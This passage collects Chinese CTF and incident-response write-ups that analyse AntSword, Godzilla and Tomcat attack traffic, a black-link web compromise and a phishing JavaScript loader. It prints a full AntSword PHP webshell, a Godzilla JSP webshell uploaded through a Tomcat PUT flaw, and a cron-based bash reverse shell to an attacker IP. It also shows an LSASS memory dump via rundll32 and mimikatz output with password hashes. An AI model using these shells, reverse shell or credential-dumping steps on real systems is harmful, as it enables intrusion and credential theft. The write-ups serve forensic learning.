  135  61;6;7;21;22;23;24;28;32;42c61;6;7;21;22;23;24;28;32;42c61;6;7;21;22;23;24;28;32;42c61;6;7;21;22;23;24;28;32;42c61;6;7;21;22;23;24;28;32;42c61;6;7;21;22;23;24;28;32;42c61;6;7;21;22;23;24;28;32;42c61;6;7;21;22;23;24;28;32;42c61;6;7;21;22;23;24;28;32;42c61;6;7;21;22;23;24;28;32;42c61;6;7;21;22;23;24;28;32;42c61;6;7;21;22;23;24;28;32;42c61;6;7;21;22;23;24;28;32;42c61;6;7;21;22;23;24;28;32;42c61;6;7;21;22;23;24;28;32;42c61;6;7;21;22;23;24;28;32;42c61;6;7;21;22;23;24;28;32;42c
  136  history
  137   bt
  ·····························
```

主要锁定在`vim alinotify.php`修改了此文件

```
[root@ip-10-0-10-1 ~]# find / -name "alinotify.php"
/www/wwwroot/127.0.0.1/api/alinotify.php
/www/wwwroot/127.0.0.1/.api/alinotify.php
```

```
[root@ip-10-0-10-1 ~]# cat /www/wwwroot/127.0.0.1/.api/alinotify.php
<?php
namespace PHPEMS;
/*
 * Created on 2013-12-26
 *
 * To change the template for this generated file go to
 * Window - Preferences - PHPeclipse - PHP - Code Templates
 */

define('PEPATH',dirname(dirname(__FILE__)));
class app
{
        public $G;

        public function __construct()
        {

                $this->ev = \PHPEMS\ginkgo::make('ev');
                $this->order = \PHPEMS\ginkgo::make('orders','bank');
        }

        public function run()
        {
                $alipay = \PHPEMS\ginkgo::make('alipay');
                $orderid = $this->ev->get('out_trade_no');
                $order = $this->order->getOrderById($orderid);
                $verify_result = $alipay->alinotify();
                if($verify_result)
                {
                        if($this->ev->get('trade_status') == 'TRADE_FINISHED' ||$this->ev->get('trade_status') == 'TRADE_SUCCESS')
                        {
                                if($order['orderstatus'] != 2)
                                {
                    $this->order->payforOrder($orderid,'alipay');
                                }
                                exit('sucess');
                        }
                        elseif($_POST['trade_status'] == 'WAIT_BUYER_PAY')
                        {
                                exit('fail');
                        }
                        else
                        {
                                exit('fail');
                        }
                }
                else
                {
                        exit('fail');
                }
        }
}

include PEPATH.'/lib/init.cls.php';
$app = new app(new ginkgo);
$app->run();
$flag2 = "flag{bL5Frin6JVwVw7tJBdqXlHCMVpAenXI9In9}";

?>
```

得到flag

```
flag{bL5Frin6JVwVw7tJBdqXlHCMVpAenXI9In9}
```

# Q7

通过本地 PC SSH到服务器并且分析黑客隐藏的flag3,将黑客使隐藏的flag3 作为 FLAG 提交

flag3在查看历史命令时已经看到

```
flag{5LourqoFt5d2zyOVUoVPJbOmeVmoKgcy6OZ}
```

# 第五章 linux实战-黑链

```
 简介
 服务器场景操作系统 Linux
服务器账号密码 root xjty110pora 端口 2222

任务环境说明
    注：样本请勿在本地运行！！！样本请勿在本地运行！！！样本请勿在本地运行！！！
    应急响应工程师小王某人收到安全设备告警服务器被植入恶意文件，请上机排查
开放题目
    漏洞修复
```

**黑链（Black Hat SEO Links）** 是指黑客通过非法手段在他人网站中植入的隐藏或伪装链接

常用的黑链检测技术

```
# 1.1 快速查找网站目录中的异常文件
find /var/www/html -type f -name "*.php" -exec grep -l "base64_decode\|eval(\$_POST\|gzinflate" {} \;

# 1.2 检测包含外链的PHP文件
grep -r "http://.*\.(ru|cn|cc|top|xyz)" /var/www/ --include="*.php"

# 1.3 检查最近修改的文件（黑客常修改的文件）
find /var/www -type f -mtime -2 -name "*.php" | head -20
```

# Q1

找到黑链添加在哪个文件 flag 格式 flag{xxx.xxx}

远程登录上服务器后，将网站文件`/var/www/html`下的`dump`下来，放到vscode里找到

因为是靶机所以不会有真实黑链，此文件作为模拟黑链存放

![](./images/33.webp)

```
flag{header.php}
```

# Q2

webshell的绝对路径 flag{xxxx/xxx/xxx/xxx/}

将`dump`下来的文件放到D盾查杀，`404.php`为`webshell`

![](./images/34.webp)

```
flag{/var/www/html/usr/themes/default/404.php}
```

# Q3

黑客注入黑链文件的 md5 md5sum file flag{md5}

即注入`webshell`的文件，D盾扫出的`poc1.js`

![](./images/35.webp)

一目了然，利用此文件进行注入`webshell`，md5一下文件名

```
flag{10c18029294fdec7b6ddab76d9367c14}
```

# Q4

攻击入口是哪里？url请求路径，最后面加/ flag{/xxxx.xxx/xxxx/x/}

因为是通过加载js文件进行的恶意代码注入，所以优先考虑XSS，翻找了`comments.php`提交不对，后来才发现给了流量包，所以就是要通过分析流量包，看何处上传了`poc1.js`文件

利用过滤器寻找`http contains "poc1.js"`

![](./images/36.webp)

`/index.php/archives/1/`嵌入加载了`poc1.js`

```
flag{/index.php/archives/1/}
```

# 第六章 流量特征分析-蚁剑流量分析

```
简介
1.木马的连接密码是多少
2.黑客执行的第一个命令是什么
3.黑客读取了哪个文件的内容，提交文件绝对路径
4.黑客上传了什么文件到服务器，提交文件名
5.黑客上传的文件内容是什么
6.黑客下载了哪个文件，提交文件绝对路径
```

参考文章：<https://goodlunatic.github.io/posts/5422d65/#%E8%9A%81%E5%89%91%E6%B5%81%E9%87%8F%E5%88%86%E6%9E%90>

需要注意的地方

判断攻击者使用的事什么编码器

路径base64字符串需要去除前两个字符串再进行解码

响应数据的头尾有额外的字符，需要先去除然后再base64解码

蚁剑webshell动态特征

使用一句话木马进行上传后，抓包可以看到会有以@ini_set(“display_errors”,”0″);@set_time_limit(0)开头

并且响应体返回结果会是base64编码混淆字符，格式为：随机数 结果 随机数

```
1.木马的连接密码是多少
2.黑客执行的第一个命令是什么
3.黑客读取了哪个文件的内容，提交文件绝对路径
4.黑客上传了什么文件到服务器，提交文件名
5.黑客上传的文件内容是什么
6.黑客下载了哪个文件，提交文件绝对路径
```

使用Wireshark搜索http，追踪http流，从上往下看

# Q1

木马连接密码

```
flag{1}
```

有很明显的蚁剑Webshell加载器特征，其实利用蚁剑去执行的各种操作都会有明显的特征，这里用ai整理了一下

**执行命令**

| 特征项 | 具体表现 | 示例 |
| --- | --- | --- |
| **参数数量** | 3个固定参数 | `p`, `s`, `e` |
| **参数含义** | p=解释器, s=命令, e=环境变量 |  |
| **参数值格式** | 全部为：2随机字符 + Base64 | `ouL2Jpbi9zaA==` |
| **解码示例** | 去掉前2字符 + Base64解码 | `ouL2Jpbi9zaA==` → `/bin/sh` |
| **命令组合** | 常包含`cd`和`&&` | `cd "/path" && ls -la` |
| **心跳检测** | 包含`echo`随机字符串 | `echo e124bc` |
| **响应前缀** | 6位hex（如 `51db70`） |  |
| **响应后缀** | 5-6位hex（如 `3b020`） |  |

**文件上传**

| 特征项 | 具体表现 | 示例 |
| --- | --- | --- |
| **参数数量** | 2个固定参数 | 路径参数 + 内容参数 |
| **参数1** | 文件路径 | Base64 + 2随机前缀 |
| **参数2** | 文件内容 | **纯十六进制字符串** |
| **内容编码** | 十六进制 → ASCII | `666C6167` → `flag` |
| **文件模式** | 通常为追加模式(`"a"`) | `fopen($f, "a")` |
| **响应内容** | 成功返回`"1"`，失败`"0"` | Base64编码的”1″或”0″ |

**文件下载/读取**

| 特征项 | 具体表现 | 示例 |
| --- | --- | --- |
| **参数数量** | 1个参数（最简单） | 仅文件路径 |
| **参数格式** | Base64 + 2随机前缀 |  |
| **常见目标** | 配置文件、数据库、flag文件 | `.php`, `.env`, `.sql`, `flag` |
| **请求时机** | 通常在目录浏览之后 | 先`ls`再`cat` |
| **响应大小** | 通常较大（文件内容） |  |
| **常见协议** | `file://` 或直接路径 | `file:///etc/passwd` |

# Q2

黑客执行的第一个命令是什么

![](./images/37.webp)

```
flag{id}
```

# Q3

黑客读取了哪个文件的内容，提交文件绝对路径

```
flag{/etc/passwd}
```

![](./images/38.webp)

# Q4

黑客上传了什么文件到服务器，提交文件名

一样的跟着顺着找就行

```
flag{flag.txt}
```

# Q5

黑客上传的文件内容是什么

丁真666

![](./images/39.webp)

## Q6

黑客下载了哪个文件，提交文件绝对路径

顺着找流量就能找到

```
flag{/var/www/html/config.php}
```

主要还是为了学习流量特征以及了解蚁剑Webshell怎么运作的

# 第六章 流量特征分析-蚂蚁爱上树

```
应急响应小组成员老狼在 waf 上下载了一段流量，请你分析黑客攻击手法，并且解答下面问题
1. 管理员Admin账号的密码是什么？
2. LSASS.exe的程序进程ID是多少？
3. 用户WIN101的密码是什么?
```

# Q1

管理员Admin账号的密码是什么？

利用Wireshark分析流量包

![](./images/40.webp)

找到蚁剑连接的流量特征，此处采用了二次编码

解码得到完整webshell

```
@ini_set("display_errors", "0");
@set_time_limit(0);
function asenc($out){return $out;};
function asoutput(){$output=ob_get_contents();ob_end_clean();echo "8cb4"."d7f7f";echo @asenc($output);echo "7d32"."eb2bb";}ob_start();try{
    // 解码三个核心参数
    $p=base64_decode(substr($_POST["lb4158df053a71"],2));  // 解释器 → "cmd"
    $s=base64_decode(substr($_POST["s35c62187bcdb2"],2));   // 命令
    $envstr=@base64_decode(substr($_POST["uec4310ea3a8b9"],2));  // 环境变量

    $d=dirname($_SERVER["SCRIPT_FILENAME"]);
    $c=substr($d,0,1)=="/"?"-c \"{$s}\"":"/c \"{$s}\"";  // Windows用/c

    // 设置PATH环境变量（Windows）
    if(substr($d,0,1)=="/"){
        @putenv("PATH=".getenv("PATH").":/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin");
    }else{
        @putenv("PATH=".getenv("PATH").";C:/Windows/system32;C:/Windows/SysWOW64;C:/Windows;C:/Windows/System32/WindowsPowerShell/v1.0/;");
    }

    // 设置自定义环境变量
    if(!empty($envstr)){
        $envarr=explode("|||asline|||", $envstr);
        foreach($envarr as $v) {
            if (!empty($v)) {
                @putenv(str_replace("|||askey|||", "=", $v));
            }
        }
    }

    // 构造完整命令
    $r="{$p} {$c}";

    // 检查函数是否可用
    function fe($f){
        $d=explode(",",@ini_get("disable_functions"));
        if(empty($d)){$d=array();}
        else{$d=array_map('trim',array_map('strtolower',$d));}
        return(function_exists($f)&&is_callable($f)&&!in_array($f,$d));
    };

    // Shellshock漏洞利用（针对Linux）
    function runshellshock($d, $c) {
        if (substr($d, 0, 1) == "/" && fe('putenv') && (fe('error_log') || fe('mail'))) {
            if (strstr(readlink("/bin/sh"), "bash") != FALSE) {
                $tmp = tempnam(sys_get_temp_dir(), 'as');
                putenv("PHP_LOL=() { x; }; $c >$tmp 2>&1");
                if (fe('error_log')) {
                    error_log("a", 1);
                } else {
                    mail("a@127.0.0.1", "", "", "-bv");
                }
            } else {
                return False;
            }
            $output = @file_get_contents($tmp);
            @unlink($tmp);
            if ($output != "") {
                print($output);
                return True;
            }
        }
        return False;
    };

    // 多方式执行命令
    function runcmd($c){
        $ret=0;
        $d=dirname($_SERVER["SCRIPT_FILENAME"]);

        // 尝试多种命令执行方式
        if(fe('system')){
            @system($c,$ret);
        }elseif(fe('passthru')){
            @passthru($c,$ret);
        }elseif(fe('shell_exec')){
            print(@shell_exec($c));
        }elseif(fe('exec')){
            @exec($c,$o,$ret);
            print(join("\n",$o));
        }elseif(fe('popen')){
            $fp=@popen($c,'r');
            while(!@feof($fp)){
                print(@fgets($fp,2048));
            }
            @pclose($fp);
        }elseif(fe('proc_open')){
            $p = @proc_open($c, array(1 => array('pipe', 'w'), 2 => array('pipe', 'w')), $io);
            while(!@feof($io[1])){
                print(@fgets($io[1],2048));
            }
            while(!@feof($io[2])){
                print(@fgets($io[2],2048));
            }
            @fclose($io[1]);
            @fclose($io[2]);
            @proc_close($p);
        }elseif(fe('antsystem')){
            @antsystem($c);
        }elseif(runshellshock($d, $c)) {
            return $ret;
        }elseif(substr($d,0,1)!="/" && @class_exists("COM")){
            // Windows COM组件方式
            $w=new COM('WScript.shell');
            $e=$w->exec($c);
            $so=$e->StdOut();
            $ret.=$so->ReadAll();
            $se=$e->StdErr();
            $ret.=$se->ReadAll();
            print($ret);
        }else{
            $ret = 127;
        }
        return $ret;
    };

    // 执行命令
    $ret=@runcmd($r." 2>&1");
    print ($ret!=0)?"ret={$ret}":"";

}catch(Exception $e){
    echo "ERROR://".$e->getMessage();
};
asoutput();die();
```

最后处有执行的命令

![](./images/41.webp)

这里我们知道蚁剑连接是在product2.php上的，所以执行添加用户很有可能也是在此，利用命令快速锁定，过滤一下无用流量

```
http.request.method=="POST" && http.request.uri matches "product2.php.*"
```

慢慢找到

![](./images/42.webp)

```
flag{password1}
```

# Q2

LSASS.exe的程序进程ID是多少？

`LSASS.exe`默认存放路径：`C:\Windows\System32\lsass.exe`

**负责用户身份验证、凭据管理和安全策略执行，存储在内存中的登录凭据使其成为攻击者窃取凭证的主要目标**

接着翻流量，流量有点多，这里引用一下`perterpan`师傅的分析

```
Rundll32.exe 是 Windows 操作系统中的一个实用程序，允许用户通过命令行运行基于 DLL 的函数。攻击者可以利用这个合法的系统工具来执行恶意操作，例如调用特定 DLL 文件中的函数来执行恶意代码
comsvcs.dll 和 MiniDump 函数
comsvcs.dll 是 Windows 系统中的一个 DLL 文件，包含与 COM+ 服务相关的功能。这个 DLL 文件中的 MiniDump 函数可以用来创建内存转储文件（memory dump），这些文件包含了系统内存的快照，可能包括敏感信息，如用户凭证

攻击流程
调用 rundll32.exe 攻击者使用 rundll32.exe 来调用 comsvcs.dll 中的 MiniDump 函数。命令格式如下：
rundll32.exe comsvcs.dll, MiniDump <PID> <DUMP_FILE_PATH> full
<PID> 是目标进程的进程 ID，例如 LSASS 的进程 ID。
<DUMP_FILE_PATH> 是要生成的转储文件路径，例如 C:\Windows\Temp\lsass.dmp。
生成 lsass.dmp 文件 这个命令会生成一个包含 LSASS 进程内存内容的转储文件，通常命名为 lsass.dmp。LSASS 进程管理着系统的用户凭证，因此这个转储文件可能包含敏感信息，如密码哈希。
使用 Mimikatz 读取凭证 攻击者随后使用 Mimikatz 等工具来读取和提取转储文件中的凭证。Mimikatz 是一个广泛使用的安全工具，可以从明
```

![](./images/43.webp)

```
flag{852}
```

# Q3

用户WIN101的密码是什么?

根据这条语句

```
·~\·m|···oa·cd /d "C:\\phpStudy\\PHPTutorial\\WWW\\onlineshop"&rundll32.exe comsvcs.dll, MiniDump 852 C:\OnlineShopBackup.zip full&echo [S]&cd&echo [E] ··
```

将下载的zip文件利用010修改为dmp文件，放到猕猴桃里得到数据

```
mimikatz # sekurlsa::minidump C:\Users\ASUS\Desktop\product2.dmp
Switch to MINIDUMP : 'C:\Users\ASUS\Desktop\product2.dmp'

mimikatz # sekurlsa::logonpasswords
Opening : 'C:\Users\ASUS\Desktop\product2.dmp' file for minidump...

Authentication Id : 0 ; 1183799 (00000000:00121037)
Session           : Interactive from 1
User Name         : win101
Domain            : VULNTARGET
Logon Server      : WIN-UH20PRD3EAO
Logon Time        : 2023/10/19 11:35:08
SID               : S-1-5-21-3374851086-947483859-3378876003-1103
        msv :
         [00000003] Primary
         * Username : win101
         * Domain   : VULNTARGET
         * NTLM     : 282d975e35846022476068ab5a3d72df
         * SHA1     : bc9ecca8d006d8152bd51db558221a0540c9d604
         * DPAPI    : 8d6103509e746ac0ed9641f7c21d7cf7
        tspkg :
        wdigest :
         * Username : win101
         * Domain   : VULNTARGET
         * Password : (null)
        kerberos :
         * Username : win101
         * Domain   : VULNTARGET.COM
         * Password : (null)
        ssp :
        credman :
```

MD5解密一下NTML

```
flag{admin#123}
```

# 第六章 流量特征分析-常见攻击事件 tomcat

附件题

```
简介
1、在web服务器上发现的可疑活动,流量分析会显示很多请求,这表明存在恶意的扫描行为,通过分析扫描的行为后提交攻击者IP  flag格式：flag{ip}，如：flag{127.0.0.1}
2、找到攻击者IP后请通过技术手段确定其所在地址 flag格式: flag{城市英文小写}
3、哪一个端口提供对web服务器管理面板的访问？ flag格式：flag{2222}
4、经过前面对攻击者行为的分析后,攻击者运用的工具是？ flag格式：flag{名称}
5、攻击者拿到特定目录的线索后,想要通过暴力破解的方式登录,请通过分析流量找到攻击者登录成功的用户名和密码？ flag格式：flag{root-123}
6、攻击者登录成功后,先要建立反弹shell,请分析流量提交恶意文件的名称？ flag格式：flag{114514.txt}
7、攻击者想要维持提权成功后的登录,请分析流量后提交关键的信息？ flag提示,某种任务里的信息
```

# Q1

在web服务器上发现的可疑活动,流量分析会显示很多请求,这表明存在恶意的扫描行为,通过分析扫描的行为后提交攻击者IP flag格式：flag{ip}，如：flag{127.0.0.1}

**端口扫描特征：**

1. **SYN扫描**：大量SYN包，很少完成三次握手
2. **全端口扫描**：短时间内访问1-65535端口
3. **固定源端口**：攻击者使用固定端口扫描

既然是找恶意扫描行为，那就要筛选出现最多的IP，可利用`Wireshark`的统计功能，找到出现频繁的IP

`统计(Statistics) → 对话(Conversations) → IPv4`

![](./images/44.webp)

可以看到`14.0.0.120`有大量的异常流量

```
flag{14.0.0.120}
```

# Q2

找到攻击者IP后请通过技术手段确定其所在地址 flag格式: flag{城市英文小写}

随便找个IP归属查询网站就行

![](./images/45.webp)

```
flag{guangzhou}
```

# Q3

哪一个端口提供对web服务器管理面板的访问？ flag格式：flag{2222}

**常见的 Web 管理面板端口**

- 80（HTTP）：不安全的网页访问
- 443（HTTPS）：安全的网页访问
- 8080：常见的备用 HTTP 端口
- 8443：常见的备用 HTTPS 端口
- 2082, 2083：cPanel 默认管理端口
- 10000：Webmin 默认管理端口
- 8006：Proxmox Virtual Environment 管理端口
- 3000：自定义和开发中的管理面板

**常见管理面板关键词**

`admin，webmin，dashboard，manage，cpanel，login`

过滤器找Web Http流量，寻找200请求成功的即可（`http.response.code == 200`），然后不光找到了`/manager`还找到了`/admin`，但是不影响，因为端口都是`8080`

![](./images/46.webp)

```
flag{8080}
```

# Q4

经过前面对攻击者行为的分析后,攻击者运用的工具是？ flag格式：flag{名称}

我们知道其http有很多404响应，判定为工具爆破，追踪流看信息即可

判定为爆破很简单，就是因为在短时间内，IP对多个路径进行了请求或者说包含大量敏感路径的爆破

过滤器`http.response.code == 404`

![](./images/47.webp)

```
flag{gobuster}
```

# Q5

攻击者拿到特定目录的线索后,想要通过暴力破解的方式登录,请通过分析流量找到攻击者登录成功的用户名和密码？ flag格式：flag{root-123}

先筛选http流量，看到了这个

![](./images/48.webp)

在`/manager/html/upload`并且上传了文件，就肯定是已经登陆成功的，跟踪流量

![](./images/49.png)

看到HTTP Basic Authentication（基本认证） 的凭证头

```
Authorization: Basic base64_encode(username:password)

Authorization: Basic YWRtaW46dG9tY2F0
```

所以得到

```
flag{admin-tomcat}
```

# Q6

攻击者登录成功后,先要建立反弹shell,请分析流量提交恶意文件的名称？ flag格式：flag{114514.txt}

上面那个流量已经看到了

若不放心，可以讲此war包下载下来，处理后包含文件`rzpmxxmm.jsp`木马文件

![](./images/50.webp)

还可以专门关注`Content-Disposition`字段，此字段包含上传文件的名称

```
Content-Disposition: form-data; name="deployWar"; filename="JXQOZY.war"
```

```
flag{JXQOZY.war}
```

# Q7

攻击者想要维持提权成功后的登录,请分析流量后提交关键的信息？ flag提示,某种任务里的信息

权限维持手段主要就关注恶意文件，定时任务和后门程序，题目提示为某种任务里的信息，即关注定时任务

可以通过查看关键路径`/bin`，看看有没有命令被修改过，作为包含Linux系统命令的目录，可以从`/bin`和查找定时任务进行信息收集

```
tcp contains "/bin"
```

注：**“HTTP数据确实会被TCP分割传输，但Wireshark等网络分析工具会自动重组TCP流，在HTTP协议视图中显示完整数据。对于搜索功能，使用’分组详情’模式会搜索重组后的数据，而’分组字节’模式只搜索单个数据包的原始内容。因此，通常不需要手动查看TCP原始流量来搜索完整的HTTP内容”**

也可通过直接筛选定时任务进行查看

```
tcp contains "crontab"
```

![](./images/51.webp)

```
flag{/bin/bash -c 'bash -i >& /dev/tcp/14.0.0.120/443 0>&1'}
```

# 第六章 流量特征分析-waf 上的截获的黑客攻击流量

附件题

```
简介
应急响应工程师小徐在 waf 上下载了一段黑客的攻击流量，请你分析黑客的攻击流量，并且找到对应的关键信息提供给应急小组协助修复漏洞

1.黑客成功登录系统的密码 flag{xxxxxxxxxxxxxxx}
2.黑客发现的关键字符串 flag{xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx}
3.黑客找到的数据库密码 flag{xxxxxxxxxxxxxxxx}
```

# Q1

1.黑客成功登录系统的密码 flag{xxxxxxxxxxxxxxx}

登陆一般是post请求，过滤http流量可以看到有`/admin/login.php`

![](./images/52.webp)

虽然看流量包很大，但是上面一找跟进就能看到其中有一个302跳转的响应，肯定就是登陆成功跳转

可恶，这个居然不对，并没有登陆成功，流量太多，利用过滤器筛选

`http.request.method == "POST"`，对应数据包为72637

后面又看了看，发现攻击IP为59的有很明显的流量攻击行为，所以锁定他的就行

![](./images/53.webp)

最后成功找到

```
flag{admin!@#pass123}
```

# Q2

黑客发现的关键字符串 flag{xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx}

找关键字字符串flag，就单纯是找。关键字筛选

有些难找，感觉就是纯找

`/images/article/a.php`在这里面的一个数据包里藏着

能找到不少包含flag的网页

```
flag{87b7cb79481f317bde90c116cf36084b}
```

# Q3

黑客找到的数据库密码 flag{xxxxxxxxxxxxxxxx}

找数据库密码，直接锁定，关键词`dbuser`和`dbpass`

`http contains "dbpass"`

![](./images/54.webp)

```
flag{e667jUPvJjXHvEUv}
```

# 第六章 流量特征分析-小王公司收到的钓鱼邮件

```
简介
服务器场景操作系统 None
服务器账号密码 None None
任务环境说明
   注：样本请勿在本地运行！！！样本请勿在本地运行！！！样本请勿在本地运行！！！
   应急响应工程师小王在 WAF 上发现了一段恶意流量，请分析流量且提交对应 FLAG
```

# Q1

下载数据包文件 hacker1.pacapng，分析恶意程序访问了内嵌 URL 获取了 zip 压缩包，该 URL 是什么将该 URL作为 FLAG 提交 FLAG（形式：flag{xxxx.co.xxxx/w0ks//?YO=xxxxxxx}） (无需 http、https)

筛选http流，发现很少，直接就能找得到

![](./images/55.webp)

```
flag{tsdandassociates.co.sz/w0ks//?YO=1702920835}
```

# Q2

下载数据包文件 hacker1.pacapng，分析获取到的 zip 压缩包的 MD5 是什么 作为 FLAG 提交 FLAG（形式：flag{md5}）

将zip导出即可，然后进行MD5加密就可以，追踪http流，直接导出分组字节流就可以（根据协议分级查找）

**协议分级（Protocol Hierarchy）是一个统计功能，用于快速分析流量组成和分布**

![](./images/56.webp)

得到

```
flag{f17dc5b1c30c512137e62993d1df9b2f}
```

# Q3

下载数据包文件 hacker1.pacapng，分析 zip 压缩包通过加载其中的 javascript 文件到另一个域名下载后续恶意程序， 该域名是什么?提交答案:flag{域名}(无需 http、https)

解压zip文件，有js文件

1. **清理脚本**：
   - 先移除所有`/*...*/`格式的注释，简化代码结构
2. **识别混淆手法**：
   - 脚本使用了字符串分割和重组的方式来绕过WAF检测
   - 关键特征是使用`+= ':'`这种字符串拼接操作
3. **定位关键代码**：
   - 直接搜索`+= ':'`可以快速找到URL拼接的位置
   - 这是攻击者隐藏恶意下载地址的关键代码段
4. **提取真实地址**：
   - 将找到的代码段复制到浏览器控制台执行
   - 执行后会得到真实的恶意软件下载地址

```
o457607380 = '';
o457607380 += 'h';
o457607380 += 't';
o457607380 += 't';
o457607380 += 'p';
o457607380 += 's';
o457607380 += ':';
o457607380 += '/';
o457607380 += '/';
o457607380 += 's';
o457607380 += 'h';
o457607380 += 'a';
o457607380 += 'k';
o457607380 += 'y';
o457607380 += 'a';
o457607380 += 's';
o457607380 += 't';
o457607380 += 'a';
o457607380 += 't';
o457607380 += 'u';
o457607380 += 'e';
o457607380 += 's';
o457607380 += 't';
o457607380 += 'r';
o457607380 += 'a';
o457607380 += 'd';
o457607380 += 'e';
o457607380 += '.';
o457607380 += 'c';
o457607380 += 'o';
o457607380 += 'm';
o457607380 += '/';
o457607380 += 'I';
o457607380 += 'h';
o457607380 += 'A';
o457607380 += '6';
o457607380 += 'F';
o457607380 += '/';
o457607380 += '6';
o457607380 += '1';
o457607380 += '6';
o457607380 += '2';
o457607380 += '3';
o457607380 += '1';
o457607380 += '6';
o457607380 += '0';
o457607380 += '3';

console.log(o457607380);
// https://shakyastatuestrade.com/IhA6F/616231603
```

```
flag{shakyastatuestrade.com}
```

# 第六章-哥斯拉4.0流量分析

```
简介
请你登录服务器结合数据包附件来分析黑客的入侵行为

用户名：root

密码：xj@gsl4.0

SSH连接：ssh root@ip -p 222
```

# Q1

1、黑客的IP是什么？

下载流量包看流量，筛选http流量，可以看到爆破目录行为，404行为较多，直接就锁定为黑客IP

![](./images/57.png)

```
flag{192.168.31.190}
```

# Q2

2、黑客是通过什么漏洞进入服务器的？（提交CVE编号）

分析要点可从请求方式，请求内容，攻击特征和响应状态去锁定CVE

锁定响应状态204

![](./images/58.webp)

PUT请求方式，具有明显特征，实在不知道是啥可以将流量包送给ai去查找

Apache Tomcat PUT方法任意文件上传漏洞，`CVE-2017-12615`

```
flag{CVE-2017-12615}
```

# Q3

3、黑客上传的木马文件名是什么？(提交文件名)

答案显而易见了

```
flag{hello.jsp}
```

# Q4

4、黑客上传的木马连接密码是什么？

看流量包就知道

```
PUT /hello.jsp/ HTTP/1.1
Host: 192.168.31.168:8080
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:130.0) Gecko/20100101 Firefox/130.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/png,image/svg+xml,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Cookie: JSESSIONID=BB06CCAD2D89AA0BACA30B2BBCE3F2CE
Upgrade-Insecure-Requests: 1
Priority: u=0, i
Content-Length: 2619

<%! String xc="1710acba6220f62b"; String pass="7f0e6f"; String md5=md5(pass+xc); class X extends ClassLoader{public X(ClassLoader z){super(z);}public Class Q(byte[] cb){return super.defineClass(cb, 0, cb.length);} }public byte[] x(byte[] s,boolean m){ try{javax.crypto.Cipher c=javax.crypto.Cipher.getInstance("AES");c.init(m?1:2,new javax.crypto.spec.SecretKeySpec(xc.getBytes(),"AES"));return c.doFinal(s); }catch (Exception e){return null; }} public static String md5(String s) {String ret = null;try {java.security.MessageDigest m;m = java.security.MessageDigest.getInstance("MD5");m.update(s.getBytes(), 0, s.length());ret = new java.math.BigInteger(1, m.digest()).toString(16).toUpperCase();} catch (Exception e) {}return ret; } public static String base64Encode(byte[] bs) throws Exception {Class base64;String value = null;try {base64=Class.forName("java.util.Base64");Object Encoder = base64.getMethod("getEncoder", null).invoke(base64, null);value = (String)Encoder.getClass().getMethod("encodeToString", new Class[] { byte[].class }).invoke(Encoder, new Object[] { bs });} catch (Exception e) {try { base64=Class.forName("sun.misc.BASE64Encoder"); Object Encoder = base64.newInstance(); value = (String)Encoder.getClass().getMethod("encode", new Class[] { byte[].class }).invoke(Encoder, new Object[] { bs });} catch (Exception e2) {}}return value; } public static byte[] base64Decode(String bs) throws Exception {Class base64;byte[] value = null;try {base64=Class.forName("java.util.Base64");Object decoder = base64.getMethod("getDecoder", null).invoke(base64, null);value = (byte[])decoder.getClass().getMethod("decode", new Class[] { String.class }).invoke(decoder, new Object[] { bs });} catch (Exception e) {try { base64=Class.forName("sun.misc.BASE64Decoder"); Object decoder = base64.newInstance(); value = (byte[])decoder.getClass().getMethod("decodeBuffer", new Class[] { String.class }).invoke(decoder, new Object[] { bs });} catch (Exception e2) {}}return value; }%><%try{byte[] data=base64Decode(request.getParameter(pass));data=x(data, false);if (session.getAttribute("payload")==null){session.setAttribute("payload",new X(this.getClass().getClassLoader()).Q(data));}else{request.setAttribute("parameters",data);java.io.ByteArrayOutputStream arrOut=new java.io.ByteArrayOutputStream();Object f=((Class)session.getAttribute("payload")).newInstance();f.equals(arrOut);f.equals(pageContext);response.getWriter().write(md5.substring(0,16));f.toString();response.getWriter().write(base64Encode(x(arrOut.toByteArray(), true)));response.getWriter().write(md5.substring(16));} }catch (Exception e){}
%>
HTTP/1.1 204
Date: Thu, 19 Sep 2024 12:50:20 GMT
```

```
flag{7f0e6f}
```

# Q5

5、黑客上传的木马解密密钥是什么？

看上面流量包

```
flag{1710acba6220f62b}
```

到这里了，先讲讲哥斯拉webshell特征吧，首先这上传的是一个哥斯拉木马

首先是**加密通信特征**

```
String xc="1710acba6220f62b";  // AES密钥
String pass="7f0e6f";          // 参数名
String md5=md5(pass+xc);       // MD5校验值
```

**动态类加载机制**

```
class X extends ClassLoader{
    public X(ClassLoader z){super(z);}
    public Class Q(byte[] cb){
        return super.defineClass(cb, 0, cb.length);
    }
}
```

- 自定义ClassLoader动态加载恶意类
- 可以实现内存马，不落地执行

哥斯拉独特特征：

- **全流量加密**：所有通信都经过AES加密
- **内存马支持**：可以加载内存驻留型后门
- **插件化架构**：支持通过payload扩展功能
- **跨平台**：Java版本可在Windows/Linux运行
- **免杀性强**：动态类加载和加密通信绕过传统检测

与冰蝎的区别：

- **哥斯拉**：使用AES加密，自定义ClassLoader，session存储payload
- **冰蝎**：早期使用DES加密，后期版本也有AES，动态编译Java类

# Q6

6、黑客连接webshell后执行的第一条命令是什么？

利用到哥斯拉流量解密工具`BlueTeamTools`

![](./images/59.webp)

然后回到流量包中去寻找，筛选http流，重点关注响应200的，这里还是挺好找的，实战另说毕竟是学习个思路

![](./images/60.webp)

```
7f0e6f=NrJ21IQ%2B5%2F5jh%2FC6iENFuzLG4QSyoIln8DjyLlej12aZxFNdvxRse%2F8UpTNrR%2FZAXX%2B%2FMj8PTkUyArg9LjASUWUNP8kwRBs1nEZJg6QW1FPflVogF8TiJoaTQKm%2BrGIR%2BS2iSMgsgHdPAFEHM3Po91H5UcZECdkNerEjPO8ueuk1NJ0EuO%2B13DXJUYC79ZgYt0py9nvCAOvgpSAAsBrwWQ%3D%3D
```

![](./images/61.webp)

```
B333AF03A314E0FBgsHdfc8+H+CXoS9AxfQOJA2wfAON7mA0Bh8Uj9S1dz9Uzz7rEVdkGAQ4e2iW2kny0F00BC7E2672E1F5
返回响应
```

